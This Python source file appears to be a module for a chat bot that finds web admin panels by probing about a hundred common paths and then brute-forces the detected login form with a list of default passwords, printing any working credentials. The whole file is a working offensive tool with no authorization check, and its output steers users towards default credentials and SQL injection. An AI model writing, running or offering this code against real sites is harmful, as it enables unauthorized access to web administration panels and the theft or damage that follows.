import aiohttp
import asyncio
from urllib.parse import urljoin, urlparse

class AdminFinder:
    
    ADMIN_PATHS = [
        'admin', 'administrator', 'admin.php', 'admin.html', 'admin.asp',
        'admin/', 'admin1', 'admin2', 'admin_area', 'admin_login',
        'admincp', 'adminhome', 'adminpanel', 'administrador', 'administrateur',
        'administration', 'adminsite', 'backend', 'backoffice',
        'controlpanel', 'cp', 'cpanel', 'dashboard', 'login',
        'login.php', 'login.html', 'login.asp', 'login/', 'manage',
        'manager', 'moderator', 'webadmin', 'webmaster',
        'wp-admin', 'wp-login.php', 'wordpress/wp-admin',
        'joomla/administrator', 'drupal/user/login',
        'phpmyadmin', 'pma', 'myadmin', 'mysql',
        'user/login', 'auth/login', 'account/login',
        'panel', 'admin_panel', 'admincontrol', 'admin_control',
        'secret', 'private', 'restricted', 'secure',
        'system', 'sysadmin', 'root', 'superuser',
        'cms', 'content', 'site/admin', 'admin/index',
        'admin/login', 'admin/home', 'admin/dashboard',
        'bb-admin', 'phpbb/admin', 'forum/admin',
        'modelsearch/admin', 'moderator.php', 'moderator.html',
        'cgi-bin/admin', 'account', 'accounts', 'user',
        'users', 'member', 'members', 'profile',
        'signin', 'signup', 'auth', 'authentication',
        'adm', 'admin_area/index.php', 'admin_area/login.php',
        'siteadmin', 'siteadmin/index.php', 'siteadmin/login.php',
        'adminpage', 'admin_page', 'admin1.php', 'admin2.php',
        'pages/admin/admin-login.php', 'admin/admin-login.php',
        'admin-login.php', 'bb-admin/index.php', 'bb-admin/login.php',
        'bb-admin/admin.php', 'admin/controlpanel.php', 'admincp/index.asp',
        'admincp/login.asp', 'admincp/index.html', 'admin/account.php',
        'adminpanel.php', 'webadmin.php', 'webadmin/index.php',
        'webadmin/admin.php', 'webadmin/login.php', 'admin/admin_login.php',
        'admin_login.php', 'panel-administracion/index.php',
        'panel-administracion/admin.php', 'modelsearch/login.php',
        'adminarea/admin.php', 'adminarea/login.php', 'panel/admin.php',
        'admin/home.php', 'pages/admin/admin-login.php', 'admin/admin.php'
    ]
    
    async def find_admin_panel(self, url):
        try:
            if not url.startswith(('http://', 'https://')):
                url = 'http://' + url
            
            result = f"🔍 **Admin Panel Finder**\n\n"
            result += f"Target: `{url}`\n"
            result += f"Testing {len(self.ADMIN_PATHS)} paths...\n\n"
            
            found_panels = []
            
            async with aiohttp.ClientSession() as session:
                tasks = []
                for path in self.ADMIN_PATHS[:100]:
                    test_url = urljoin(url, path)
                    tasks.append(self._check_url(session, test_url))
                
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                for i, res in enumerate(results):
                    if res and isinstance(res, dict) and res.get('found'):
                        found_panels.append(res)
            
            if found_panels:
                result += f"✅ **Found {len(found_panels)} Admin Panel(s):**\n\n"
                for panel in found_panels[:20]:
                    result += f"• `{panel['url']}`\n"
                    result += f"  Status: {panel['status']} | Size: {panel['size']} bytes\n"
                    if panel.get('title'):
                        result += f"  Title: {panel['title']}\n"
                    result += "\n"
                
                if len(found_panels) > 20:
                    result += f"... and {len(found_panels) - 20} more\n\n"
            else:
                result += "❌ No admin panels found\n\n"
            
            result += "⚠️ **Next Steps:**\n"
            result += "• Use /adminbrute to brute force login\n"
            result += "• Try default credentials\n"
            result += "• Check for SQL injection\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def _check_url(self, session, url):
        try:
            async with session.get(
                url,
                timeout=aiohttp.ClientTimeout(total=5),
                allow_redirects=True
            ) as response:
                
                if response.status in [200, 301, 302, 401, 403]:
                    content = await response.text()
                    
                    admin_keywords = [
                        'login', 'admin', 'password', 'username',
                        'dashboard', 'panel', 'control', 'cms',
                        'authentication', 'signin', 'log in'
                    ]
                    
                    content_lower = content.lower()
                    keyword_count = sum(1 for kw in admin_keywords if kw in content_lower)
                    
                    if keyword_count >= 2 or response.status in [401, 403]:
                        
                        title = ''
                        if '<title>' in content:
                            start = content.find('<title>') + 7
                            end = content.find('</title>')
                            if end > start:
                                title = content[start:end].strip()[:50]
                        
                        return {
                            'found': True,
                            'url': str(response.url),
                            'status': response.status,
                            'size': len(content),
                            'title': title
                        }
        
        except:
            pass
        
        return {'found': False}
    
    async def brute_admin_login(self, url, username='admin'):
        try:
            result = f"🔨 **Admin Panel Brute Force**\n\n"
            result += f"Target: `{url}`\n"
            result += f"Username: `{username}`\n\n"
            
            common_passwords = [
                'admin', 'password', '123456', '12345678', 'admin123',
                'root', 'toor', 'pass', 'test', 'password123',
                'admin@123', 'administrator', 'qwerty', '1234',
                'admin1', 'admin@', 'admin!', 'admin#',
                'master', 'super', 'default', 'system',
                'letmein', 'welcome', 'changeme', 'passw0rd'
            ]
            
            result += f"Testing {len(common_passwords)} passwords...\n\n"
            
            found = False
            tested = 0
            
            async with aiohttp.ClientSession() as session:
                html = await self._fetch_page(session, url)
                
                form_data = self._extract_form_fields(html)
                
                if not form_data:
                    return result + "❌ Could not detect login form"
                
                for password in common_passwords[:30]:
                    tested += 1
                    
                    login_success = await self._attempt_login(
                        session, url, username, password, form_data
                    )
                    
                    if login_success:
                        found = True
                        result += f"✅ **SUCCESS!**\n\n"
                        result += f"Username: `{username}`\n"
                        result += f"Password: `{password}`\n"
                        result += f"Attempts: {tested}\n"
                        break
                    
                    await asyncio.sleep(0.5)
            
            if not found:
                result += f"❌ Password not found\n"
                result += f"Tested: {tested} passwords\n\n"
                result += "💡 **Try:**\n"
                result += "• Custom wordlist\n"
                result += "• SQL injection on login\n"
                result += "• Default credentials for detected CMS\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def _fetch_page(self, session, url):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=10)) as response:
                return await response.text()
        except:
            return ""
    
    def _extract_form_fields(self, html):
        fields = {}
        
        username_patterns = ['user', 'username', 'login', 'email', 'account']
        password_patterns = ['pass', 'password', 'pwd']
        
        for pattern in username_patterns:
            if f'name="{pattern}"' in html or f"name='{pattern}'" in html:
                fields['username_field'] = pattern
                break
        
        for pattern in password_patterns:
            if f'name="{pattern}"' in html or f"name='{pattern}'" in html:
                fields['password_field'] = pattern
                break
        
        if 'username_field' in fields and 'password_field' in fields:
            return fields
        
        return None
    
    async def _attempt_login(self, session, url, username, password, form_data):
        try:
            payload = {
                form_data['username_field']: username,
                form_data['password_field']: password,
                'submit': 'Login',
                'login': 'Login'
            }
            
            async with session.post(
                url,
                data=payload,
                timeout=aiohttp.ClientTimeout(total=10),
                allow_redirects=False
            ) as response:
                
                content = await response.text()
                
                success_indicators = ['dashboard', 'welcome', 'logout', 'admin panel']
                fail_indicators = ['incorrect', 'invalid', 'failed', 'wrong', 'error']
                
                content_lower = content.lower()
                
                if any(indicator in content_lower for indicator in success_indicators):
                    return True
                
                if response.status in [301, 302]:
                    location = response.headers.get('Location', '')
                    if 'dashboard' in location or 'admin' in location:
                        return True
                
                return False
        
        except:
            return False
